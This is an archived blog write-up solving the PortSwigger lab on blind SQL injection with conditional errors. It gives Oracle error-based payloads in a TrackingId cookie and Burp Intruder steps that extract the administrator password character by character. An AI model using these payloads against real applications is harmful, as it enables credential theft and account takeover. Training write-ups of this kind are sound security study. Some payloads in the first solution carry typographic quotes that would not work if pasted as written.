# 1.8 Lab

- **Source URL:** https://cyberw1ng.medium.com/1-8-lab-blind-sql-injection-with-conditional-errors-2023-da84a7836bcd?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240731002148/https://cyberw1ng.medium.com/1-8-lab-blind-sql-injection-with-conditional-errors-2023-da84a7836bcd
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/4546 (id 4546)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 1.8 Lab: Blind SQL injection with conditional errors | 2023

## This Application performs the same as the previous one. The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows. If the SQL query causes an error, then the application returns a custom error message. The db has a table called users, with columns as username and password. You need to find out the password of the administrator user | Karthikeyan Nagaraj

## Description

This lab contains a [blind SQL injection](https://portswigger.net/web-security/sql-injection/blind) vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows. If the SQL query causes an error, then the application returns a custom error message.

The database contains a different table called `users`, with columns called `username` and `password`. You need to exploit the blind SQL injection vulnerability to find out the password of the `administrator` user.

To solve the lab, log in as the `administrator` user.

## Pre-Requisite

Find the type of database using the below SQL Injection cheat sheet

## Solution

1. Capture the request of the homepage and send it to the repeater
2. we know that there is a tracking cookie where the vulnerability lies
3. Inject the query at the end of `TrackingId` like below
`‘|| (SELECT CASE WHEN LENGTH(password)>5 THEN ‘’ ELSE TO_CHAR(1/0) END FROM users WHERE username=’administrator’) ||’`
4. The query uses a boolean-based blind injection technique to check the length of the password for the administrator user in the ‘users’ table. If the password length is greater than 5, it returns an empty string — `200 status code;` otherwise, it triggers a division by zero error — `500 status code.`
5. we have to find the length of the admin password by incrementing the length of the password value from 5 to 30( assuming that, the password is not more than 30 characters)
6. The Above process can be automated by sending this request to the intruder → adding 5 as payload position → Setting numbers payload type → setting 5 as `From` value, 30 as `To` value and 1 as `Step` value → start attack → we will get the length of the password where the length of the payload changes first.
7. Now, we know that the length of the password is 20 from step 6. So we have to find the letters of the password
8. Go to the repeater and use the below query as we did for the previous one 
`‘|| (SELECT CASE WHEN SUBSTR(password,1,1)=’a’ THEN ‘’ ELSE TO_CHAR(1/0) END FROM users WHERE username=’administrator’) ||’`
9. This SQL injection query attempts to determine if the first character of the password for the ‘administrator’ user in the ‘users’ table is ‘a’. If it is true, it returns an empty string — `200 status code`; otherwise, it triggers a division by zero error — `500 status code`.
10. We have to keep changing the letters from ‘a’ to ‘z’ and ‘0’ to ‘9’ to find the actual letters of the password. So we have to automate this thing using Intruder.
11. Send the request to Intruder → from substring add the first **1**
**‘a’**
 as the second payload position →Choose Cluster Bomb
12. → Select Numbers as payload type for payload 1 → give 1 as `From` value, 20 as `To` value and 1 as `Step` value
13. → Select Bruteforcer as payload type for payload 2 → give 1 as value for `min length` and `max length` and start the attack.
14. After the Attack is Completed, click the Filter items, select the 200 status code, and click Apply. This will filter out the Valid letters that are present in the password.
15. Click on the Payload1 Column to Sort out the letters starting from 1st value.
16. Note down the letters in that order and use that 20-letter password to log in to the administrator account to Solve the lab

## Solution 2 — Portswigger Lab

1. Visit the front page of the shop, and use Burp Suite to intercept and modify the request containing the `TrackingId` cookie. For simplicity, let's say the original value of the cookie is `TrackingId=xyz`.
2. Modify the `TrackingId` cookie, appending a single quotation mark to it:
```
TrackingId=xyz'
```
Verify that an error message is received.
3. Now change it to two quotation marks:`TrackingId=xyz''`Verify that the error disappears. This suggests that a syntax error (in this case, the unclosed quotation mark) is having a detectable effect on the response.
4. You now need to confirm that the server is interpreting the injection as a SQL query i.e. that the error is a SQL syntax error as opposed to any other kind of error. To do this, you first need to construct a subquery using valid SQL syntax. Try submitting:
```
TrackingId=xyz'||(SELECT '')||'
```
In this case, notice that the query still appears to be invalid. This may be due to the database type — try specifying a predictable table name in the query:
```
TrackingId=xyz'||(SELECT '' FROM dual)||'
```
As you no longer receive an error, this indicates that the target is probably using an Oracle database, which requires all `SELECT` statements to explicitly specify a table name.
5. Now that you’ve crafted what appears to be a valid query, try submitting an invalid query while still preserving valid SQL syntax. For example, try querying a non-existent table name:
```
TrackingId=xyz'||(SELECT '' FROM not-a-real-table)||'
```
This time, an error is returned. This behavior strongly suggests that your injection is being processed as a SQL query by the back-end.
6. As long as you make sure to always inject syntactically valid SQL queries, you can use this error response to infer key information about the database. For example, in order to verify that the `users` table exists, send the following query:
```
TrackingId=xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||'
```
As this query does not return an error, you can infer that this table does exist. Note that the `WHERE ROWNUM = 1` condition is important here to prevent the query from returning more than one row, which would break our concatenation.
7. You can also exploit this behavior to test conditions. First, submit the following query:
```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```
Verify that an error message is received.
8. Now change it to:
```
TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```
Verify that the error disappears. This demonstrates that you can trigger an error conditionally on the truth of a specific condition. The `CASE` statement tests a condition and evaluates to one expression if the condition is true, and another expression if the condition is false. The former expression contains a divide-by-zero, which causes an error. In this case, the two payloads test the conditions `1=1` and `1=2`, and an error is received when the condition is `true`.
9. You can use this behavior to test whether specific entries exist in a table. For example, use the following query to check whether the username `administrator` exists:
```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```
Verify that the condition is true (the error is received), confirming that there is a user called `administrator`.
10. The next step is to determine how many characters are in the password of the `administrator` user. To do this, change the value to:
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```
This condition should be true, confirming that the password is greater than 1 character in length.
11. Send a series of follow-up values to test different password lengths. Send:
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>2 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```
Then send:
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>3 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```
And so on. You can do this manually using [Burp Repeater](https://portswigger.net/burp/documentation/desktop/tools/repeater), since the length is likely to be short. When the condition stops being true (i.e. when the error disappears), you have determined the length of the password, which is in fact 20 characters long.
12. After determining the length of the password, the next step is to test the character at each position to determine its value. This involves a much larger number of requests, so you need to use [Burp Intruder](https://portswigger.net/burp/documentation/desktop/tools/intruder). Send the request you are working on to Burp Intruder, using the context menu.
13. In the Positions tab of Burp Intruder, change the value of the cookie to:
```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```
This uses the `SUBSTR()` function to extract a single character from the password, and test it against a specific value. Our attack will cycle through each position and possible value, testing each one in turn.
14. Place payload position markers around the final `a` character in the cookie value. To do this, select just the `a`, and click the "Add §" button. You should then see the following as the cookie value (note the payload position markers):
`TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
15. To test the character at each position, you’ll need to send suitable payloads in the payload position that you’ve defined. You can assume that the password contains only lowercase alphanumeric characters. Go to the Payloads tab, check that “Simple list” is selected, and under “Payload settings” add the payloads in the range a — z and 0–9. You can select these easily using the “Add from list” drop-down.
16. Launch the attack by clicking the “Start attack” button or selecting “Start attack” from the Intruder menu.
17. Review the attack results to find the value of the character at the first position. The application returns an HTTP 500 status code when the error occurs, and an HTTP 200 status code normally. The “Status” column in the Intruder results shows the HTTP status code, so you can easily find the row with 500 in this column. The payload showing for that row is the value of the character at the first position.
18. Now, you simply need to re-run the attack for each of the other character positions in the password, to determine their value. To do this, go back to the main Burp window, and the Positions tab of Burp Intruder, and change the specified offset from 1 to 2. You should then see the following as the cookie value:
`TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,2,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
19. Launch the modified attack, review the results, and note the character at the second offset.
20. Continue this process testing offsets 3, 4, and so on, until you have the whole password.
21. In the browser, click “My Account” to open the login page. Use the password to log in as the `administrator` user.

If you would like to support me so that I can create more free content — [https://www.buymeacoffee.com/cyberw1ng](https://www.buymeacoffee.com/cyberw1ng)

Thank you for Reading!

Happy Hacking \~

`Author: Karthikeyan Nagaraj ~ Cyberw1ng`
Telegram Channel for Ethical Hacking Dumps — [https://t.me/ethicalhackingessentials](https://t.me/ethicalhackingessentials)
